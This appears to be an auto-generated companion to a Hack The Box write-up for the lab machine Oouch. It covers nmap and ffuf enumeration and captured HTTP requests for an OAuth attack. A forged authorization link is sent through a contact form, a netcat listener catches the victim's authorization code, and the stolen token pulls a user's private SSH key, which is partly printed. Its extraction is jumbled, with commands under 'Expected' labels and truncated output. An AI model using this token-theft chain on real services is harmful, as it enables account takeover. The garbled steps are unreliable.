# Oouch - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0032284DB0CC21B9`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Oouch/oouch-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Oouch/oouch-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Oouch - Write-up.

## Concept

Reproduce the documented solution for Oouch - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Oouch - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Let’s discover available services with a nmap scan:
- We’ll use ffuf for directory busting:
- provider site account (the oAuth authorization) (http://authorization.oouch.htb:8000/oauth/authorize/)
- provider site account (the oAuth authorization) (http://authorization.oouch.htb:8000/oauth/authorize/) (command 2)

## Tools

nmap, ffuf, burpsuite, wget, netcat, python, strings, file, git, docker

## Phases

### recon: Let’s discover available services with a nmap scan:

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.022s latency).
Not shown: 65531 closed ports
PORT
STATE SERVICE VERSION
21/tcp
open ftp
vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--
1 ftp
ftp
49 Feb 11 19:34 project.txt
| ftp-syst:
|
STAT:
| FTP server status:
|
Connected to {target_ip}
|
Logged in as ftp
|
TYPE: ASCII
|
Session bandwidth limit in byte/s is 30000
|
Session timeout in seconds is 300
|
Control connection is plain text
|
Data connections will be plain text
|
At session startup, client count was 1
|
vsFTPd 3.0.3 - secure, fast, stable
|_End of status
```

**Expected:** $ sudo nmap -p- -sSVC {target_ip} -oA nmap_full
[sudo] password for noraj:
Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-29 23:51 CEST
WARNING: Service {target_ip}:8000 had already soft-matched rtsp, but now soft-matched sip;
ignoring second value

### enumeration: We’ll use ffuf for directory busting:

, →

**Expected:** $ ffuf -u http://{target_ip}:5000/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/common.txt
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.1.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://{target_ip}:5000/FUZZ
:: Wordlist
: FUZZ: /home/noraj/CTF/tools/SecLists/Discovery/Web-Content/common.txt
:: Follow redirects : true
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
________________________________________________
...
about
[Status: 200, Size: 1828, Words: 414, Lines: 55]
contact
[Status: 200, Size: 1828, Words: 414, Lines: 55]
documents
[Status: 200, Size: 1828, Words: 414, Lines: 55]
home
[Status: 200, Size: 1828, Words: 414, Lines: 55]
logout
[Status: 200, Size: 1828, Words: 414, Lines: 55]
login
[Status: 200, Size: 1828, Words: 414, Lines: 55]
oauth
[Status: 200, Size: 1828, Words: 414, Lines: 55]
profile
[Status: 200, Size: 1828, Words: 414, Lines: 55]
register
[Status: 200, Size: 2109, Words: 517, Lines: 64]
:: Progress: [4658/4

### analysis: provider site account (the oAuth authorization) (http://authorization.oouch.htb:8000/oauth/authorize/)

→ , → ,

Documented artifact:
GET
/oauth/authorize/?client_id=UDBtC8HhZI18nJ53kJVJpXp4IIffRhKEXZ0fSd82&response_type=code&redirect_uri=http://consumer.oouch.htb:5000/oauth/connect/token&scope=read

**Expected:** Host: authorization.oouch.htb:8000
...

### analysis: provider site account (the oAuth authorization) (http://authorization.oouch.htb:8000/oauth/authorize/) (command 2)

→ , → ,

Documented artifact:
HTTP/1.1

**Expected:** Host: authorization.oouch.htb:8000
...

### exploitation: 3. The attacker confirms the authorization by clicking the Authorize button (http://authorization.oouch.htb:8000/oauth/authorize/)

→ , → ,

Documented artifact:
POST
/oauth/authorize/?client_id=UDBtC8HhZI18nJ53kJVJpXp4IIffRhKEXZ0fSd82&response_type=code&redirect_uri=http://consumer.oouch.htb:5000/oauth/connect/token&scope=read

**Expected:** Host: authorization.oouch.htb:8000

### exploitation: 3. The attacker confirms the authorization by clicking the Authorize button (http://authorization.oouch.htb:8000/oauth/authorize/) (command 2)

→ , → ,

Documented artifact:
HTTP/1.1

**Expected:** Host: authorization.oouch.htb:8000

### analysis: contact form (pseudo-SSRF that we’ll see just after).

, →

Documented artifact:
POST /contact HTTP/1.1
Host: oouch.htb:5000
...

**Expected:** csrf_token=IjQ0ZTk3YTcxZTJkMTUzMjdkODBmZWJlOTk3MWVhNjFlNDQ3YThkMTIi.XvuH3Q.BYECgUUU9-
nRB3hYE9dOPPi_4dA&textfield=http%3A%2F%2Fconsumer.oouch.htb%3A5000%2Foauth%2Fconnect%2Ftoken%3Fcode%3DSrwh8xkKLMf1VDre8HmqGieVQ1aY1C&submit=Send

### analysis: Let’s use ffuf to find it, rather straightforward:

→ , → ,

**Expected:** $ ffuf -u http://authorization.oouch.htb:8000/oauth/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/common.txt
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.1.0-git
________________________________________________
...
:: Method
: GET
:: URL
: http://authorization.oouch.htb:8000/oauth/FUZZ
:: Wordlist
: FUZZ: /home/noraj/CTF/tools/SecLists/Discovery/Web-Content/common.txt
:: Follow redirects : true
:: Calibration
: false
:: Timeout
: 10
:: Threads
: 40
:: Matcher
: Response status: 200,204,301,302,307,401,403
________________________________________________
...
applications
[Status: 401, Size: 0, Words: 1, Lines: 1]
:: Progress: [4658/4658] :: Job [1/1] :: 258 req/sec :: Duration: [0:00:18] :: Errors: 0 ::
...
$ ffuf -u http://authorization.oouch.htb:8000/oauth/applications/FUZZ -r -c -w
~/CTF/tools/SecLists/Discovery/Web-Content/common.txt
...
/'___\ /'___\
/'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\
\ \_\ \ \____/ \ \_\
\/_/
\/_/
\/___/
\/_/
...
v1.1.0-git
_____________________

### analysis: If we confirm the authorization we receive the Authorization Grant URL like earlier.

, →

```python
$ nc -nlvp 8888
Connection from {target_ip}:41502
GET /?code=68fq0Y8Anbh0Elid3ERKvrb9UCzsbO HTTP/1.1
Host: {target_ip}:8888
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:77.0) Gecko/20100101 Firefox/77.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer:
http://authorization.oouch.htb:8000/oauth/authorize/?response_type=code&client_id=ZOm8R6GdrX3CacO5mvG3pVuSYcKQWXrpN8aSCDuX&redirect_uri=http://{target_ip}:8888/&grant_type=authorization_code&client_secret=Wy3JSx7w98SUgoKC1SldvjndEVATgXnoh7WgkLWNkWSWlgnxUniRqHbIRsGAZvxsMQUo1bB2XojK3jNZ7lCCpdIBIkCXspP4H2SveQ3GXHd49F3ACp3mgFddkIcmDJAs
```

**Expected:** Connection: close
Upgrade-Insecure-Requests: 1

### analysis: POST (as explained in Oracle oAuth doc anyway). The doc also tells us which params to use.

→ ,

Documented artifact:
POST /oauth/token/ HTTP/1.1
Host: authorization.oouch.htb:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:77.0) Gecko/20100101 Firefox/77.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Cookie: sessionid=08lyfd5lxftdn9v5gd7knjxok4unsf0e;
csrftoken=w8Q1tZ5XGQnYIfsjJMNksuQoCg5yYHOtkiWHEK2j8Xsu4ti75whbRr32oLBxC6bZ

**Expected:** Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
Content-Length: 223

### analysis: By using this endpoint we gain nothing:

, →

Documented artifact:
GET /api/get_user/?access_token=Xkuzgir8C38MeCv2xyq08PFMDF5NwX HTTP/1.1
Host: authorization.oouch.htb:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:77.0) Gecko/20100101 Firefox/77.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Cookie: csrftoken=34Evh3Q30RWq1vsa9yWKKc49TXMo3c2TNv96AXeKrL4qD3ZLf9JbDwzKtjRzFPn5;
sessionid=08lyfd5lxftdn9v5gd7knjxok4unsf0e

**Expected:** Upgrade-Insecure-Requests: 1
...
{
"username"
:
"qtc"
,
"firstname"
:
""
,
"lastname"
:
""
,
"email"
:
"qtc@nonexistend.nonono"
}

### analysis: 2020-08-01

, → , → , → , → , →

Documented artifact:
GET /api/get_ssh/?access_token=Xkuzgir8C38MeCv2xyq08PFMDF5NwX HTTP/1.1
Host: authorization.oouch.htb:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:77.0) Gecko/20100101 Firefox/77.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Connection: close
Cookie: csrftoken=34Evh3Q30RWq1vsa9yWKKc49TXMo3c2TNv96AXeKrL4qD3ZLf9JbDwzKtjRzFPn5;
sessionid=08lyfd5lxftdn9v5gd7knjxok4unsf0e

**Expected:** Upgrade-Insecure-Requests: 1
...
{
"ssh_server"
:
"consumer.oouch.htb"
,
"ssh_user"
:
"qtc"
,
"ssh_key"
:
"-----BEGIN OPENSSH PRIVATE
KEY-----
...
\n
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
\n
NhAAAAAwEAAQAAAYEAqQvHuKA1i28D1ldvVbFB8PL7ARxBNy8Ve/hfW/V7cmEHTDTJtmk7
\n
LJZzc1djIKKqYL8eB0ZbVpSmINLfJ2xnCbgRLyo5aEbj1Xw+fdr9/yK1Ie55KQjgnghNdg
\n
reZeDWnTfBrY8sd18rwBQpxLphpCR367M9Muw6K31tJhNlIwKtOWy5oDo/O88UnqIqaiJV
\n
ZFDpHJ/u0uQc8zqqdHR1HtVVbXiM3u5M/6tb3j98Rx7swrNECt2WyrmYorYLoTvGK4frIv
\n
bv8lvztG48WrsIEyvSEKNqNUfnRGFYUJZUMridN5iOyavU7iY0loMrn2xikuVrIeUcXRbl
\n
zeFwTaxkkChXKgYdnWHs+15qrDmZTzQYgamx7+vD13cTuZqKmHkRFEPDfa/PXloKIqi2jA
\n
tZVbgiVqnS0F+4BxE2T38q//G513iR1EXuPzh4jQIBGDCciq5VNs3t0un+gd5Ae40esJKe
\n
VcpPi1sKFO7cFyhQ8EME2DbgMxcAZCj0vypbOeWlAAAFiA7BX3cOwV93AAAAB3NzaC1yc2
\n
EAAAGBAKkLx7igNYtvA9ZXb1WxQfDy+wEcQTcvFXv4X1v1e3JhB0w0ybZpOyyWc3NXYyCi
\n
qmC/HgdGW1aUpiDS3ydsZwm4ES8qOWhG49V8Pn3a/f8itSHueSkI4J4ITXYK3mXg1p03wa
\n
2PLHdfK8AUKcS6YaQkd+uzPTLsOit9bSYTZSMCrTlsuaA6PzvPFJ6iKmoiVWRQ6Ryf7tLk
\n
HPM6qnR0dR7VVW14jN7uTP+rW94/fEce7MKzRArdlsq5mKK2C6E7xiuH6yL27/Jb87RuPF
\n
q7CBMr0hCjajVH50RhWFCWVDK4nTeYjsmr1
...
----END OPENSSH PRIVATE
...
KEY-----"
}

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Oouch/oouch-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Oouch/oouch-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
